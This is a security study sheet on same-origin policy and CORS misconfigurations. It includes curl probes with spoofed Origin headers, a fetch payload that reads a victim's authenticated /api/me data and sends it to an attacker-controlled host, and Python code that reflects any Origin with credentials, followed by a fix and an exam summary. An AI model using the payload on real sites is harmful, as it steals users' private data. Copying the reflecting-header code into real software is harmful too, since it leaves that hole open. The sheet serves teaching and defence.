# Same-Origin Policy & CORS misconfigurations

**SOP**: origin = scheme + host + port. A page may *send* to other origins (forms, links, img) but
not *read* responses unless the target allows it with CORS headers.

## Test CORS
```bash
curl -si $T/api/me -H 'Origin: http://evil.com' | grep -i 'access-control'
curl -si $T/api/me -H 'Origin: null'            | grep -i 'access-control'
curl -si $T/api/me -H 'Origin: http://target.evil.com' | grep -i 'access-control'
```
| Response | Problem |
|---|---|
| `Access-Control-Allow-Origin: *` | public data readable by any site (no cookies though) |
| ACAO reflects your Origin + `Access-Control-Allow-Credentials: true` | **any site can read the victim's authenticated data** |
| `null` allowed + credentials | sandboxed iframe exploit |
| Prefix/suffix regex (`target.com.evil.com`) | bypassable origin check |
| Access control based on the `Origin` header alone | spoof it with curl (deck) |

## Exploit (reflected origin + credentials)
```html
<script>fetch('http://TARGET/api/me',{credentials:'include'}).then(r=>r.text())
 .then(t=>fetch('http://YOU/?d='+btoa(t)))</script>
```
Also from the deck: long `Access-Control-Max-Age` caches stale policies; trust between sites means
compromising one exposes the other.

## Why it happens
The API sets CORS headers that let **other origins read responses with the user's cookies**:
reflecting any `Origin` (or `null`, or matching with a sloppy regex like `endswith("target.com")`)
together with `Access-Control-Allow-Credentials: true`.
```python
resp.headers["Access-Control-Allow-Origin"] = request.headers.get("Origin")   # reflects evil.com
resp.headers["Access-Control-Allow-Credentials"] = "true"
```

## Fix
- Exact allowlist of trusted origins (full scheme+host+port match); never reflect arbitrary or
  `null` origins with credentials; no CORS at all if not needed.

**Explain it (exam)**: "CORS misconfiguration (CWE-942): the API reflects any Origin with
`Allow-Credentials: true`, so a malicious page can read the victim's `/api/me` response. Fix: strict
origin allowlist."
